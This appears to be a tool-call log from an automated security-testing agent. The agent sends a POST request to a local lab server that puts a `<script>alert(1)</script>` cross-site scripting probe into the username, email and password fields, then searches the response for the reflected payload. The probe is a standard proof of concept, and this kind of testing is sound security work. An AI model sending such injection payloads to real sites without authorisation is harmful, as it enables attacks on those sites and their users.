# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: xss_all_fields_script
- **Call ID**: 3KslulPTJPrAHuHpGNOmjKQ3V5c

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: <script>alert(1)</script>
method: POST
post-params: username=<script>alert(1)</script>&email=<script>alert(1)</script>&password=<script>alert(1)</script>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32859/send.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32859/send.php)
[info] request packet (392 bytes):
POST /send.php HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 143

username=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&email=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&password=%3Cscript%3Ealert%281%29%3C%2Fscript%3E
[info] remote 127.0.0.1:32859 is open
[info] dns: 138ns, connect: 642.176µs, server: 1.814193ms, total: 3.420952ms
[info] response: HTTP/1.1 302 Found (body size: 18568)
[info] response packet [size:18756] saved to /home/djx/yakit-projects/temp/http-response-57517518.txt
[info] response packet too large (18756 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: <script>alert(1)</script>
``````````

## STDERR

(empty)
